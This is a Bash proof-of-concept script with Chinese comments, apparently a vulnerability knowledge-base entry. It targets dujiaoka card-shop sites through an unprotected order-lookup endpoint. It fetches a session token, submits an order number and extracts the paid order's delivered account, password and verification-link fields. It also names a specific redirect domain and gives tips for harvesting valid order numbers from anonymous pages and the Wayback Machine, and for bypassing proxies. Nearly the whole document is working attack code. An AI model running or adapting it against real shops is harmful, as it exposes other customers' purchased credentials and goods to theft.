#!/usr/bin/env bash
# 独角数卡 dujiaoka 变体：POST /search-order-by-sn 零 Turnstile 查单口 → 直出已支付单兑换凭证区
# 增量条目：主体判据见 kb#27817（/order-search 查单面）与 kb#27902（/detail-order-sn 零鉴权读单），
# 本条只覆盖 kb#27817 未收录的入口 /search-order-by-sn 与 301 跳板域。
#
# 用法: bash poc.sh https://<HOST> <16位ORDER_SN>
set -u
H="${1:?usage: bash poc.sh https://<HOST> <ORDER_SN>}"
SN="${2:?usage: bash poc.sh https://<HOST> <ORDER_SN>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CURL=(curl -4 -sk --noproxy '*' -A "$UA" --max-time 30)

echo '== 0) 301 跳板域（可选，换了两跳域时用）=='
# 期望：HTTP/2 301 / 162B / location: https://<主站>/ ；两个子域响应 sha 相同
"${CURL[@]}" -D - -o /dev/null "https://sorryios.cc/" | sed -n '1,8p'

echo '== 1) 取 _token 与会话（二者必须配对）=='
"${CURL[@]}" -c ck.txt "$H/order-search" -o os.html -w 'order-search: %{http_code} %{size_download}B\n'
T=$(grep -oE 'name="_token" value="[^"]+"' os.html | head -1 | sed 's/.*value="//;s/"//')
[ -z "$T" ] && { echo '[!] 未取到 _token：先确认是 dujiaoka /order-search 且页面 200'; exit 1; }
echo "    _token=${T:0:8}…(已截断)"

echo '== 2) 判形：查单表单清单 + Turnstile 字面量计数 =='
grep -oE 'action="[^"]*(search-order-by-[a-z]+|create-order)"' os.html | sort -u
N=$(grep -ciE 'turnstile|cf-turnstile|sitekey|challenges\.cloudflare|人机验证' os.html)
echo "    Turnstile 字面量命中数 = $N  (期望 0；非 0 则服务端侧有人机验证，本条前提不成立)"

echo '== 3) 主判据：POST /search-order-by-sn =='
"${CURL[@]}" -b ck.txt -X POST "$H/search-order-by-sn" \
  -H "Origin: $H" -H "Referer: $H/order-search" \
  --data-urlencode "_token=$T" --data-urlencode "order_sn=$SN" \
  -o r.html -w 'search-order-by-sn: %{http_code} %{size_download}B\n'
echo -n '    兑换凭证区命中数: '; grep -c '兑换凭证信息' r.html
echo -n '    交付字段: '; grep -oE '【(账号|密码|验证码查询链接|教程[^】]*)】' r.html | sort -u | tr '\n' ' '; echo

echo '== 4) 等价性核对：与零鉴权读单页 sha256 比对 =='
"${CURL[@]}" "$H/detail-order-sn/$SN" -o d.html -w 'detail-order-sn: %{http_code} %{size_download}B\n'
sha256sum r.html d.html

echo '== 5) 阴性对照（换成不存在/他站单号再跑一次本脚本的 3~4 步）=='
echo '    期望软 404：HTTP 200 但正文「订单不存在」、无订单号/无交付区（该站形态 16437B）'

echo '== 6) 旁证：后台面 =='
"${CURL[@]}" -o /dev/null -w '/admin: %{http_code} %{size_download}B  (nginx 原生 404 = 不比同类站更弱)\n' "$H/admin"

# ---------------------------------------------------------------------------
# 判读要点
#  1) 419 / 1558B「Page Expired」= 只带了 body 里的 _token、没带同响应的 cookie jar。
#     这是会话配对问题，不是防护；补 -b ck.txt 重放即可。切勿据此判「有 CSRF 防护」。
#  2) 两条路径（POST 查单 / GET 读单）返回 sha256 完全一致 ⇒ 查单口一旦命中就等于直接取货，
#     报告里应按「同一数据面、两个入口」表述，不要当成两个独立漏洞重复计分。
#  3) 交付区可能是「账号型」（【账号】【密码】【验证码查询链接】）而非纯码型；
#     账号型没有可送 verify 接口的候选码，别硬套纯码验证流程。
#  4) 跨站单号不命中只说明订单库不共享，不等于本站无此漏洞；每个实例必须用同站真实单号做正控。
#  5) 单号来源：同站 /bill/{sn}、/pay/*/{sn}、/check-order-status/{sn}、/pay-gateway/.../{sn}
#     匿名页，以及 Wayback CDX 收录的历史 URL；16 位 Str::random(16) 不可枚举，不要猜。
#  6) 一律 -4 -sk --noproxy '*' 直连；走平台 mitm 代理会改写响应，是本类目标最常见的假阴性来源。
# ---------------------------------------------------------------------------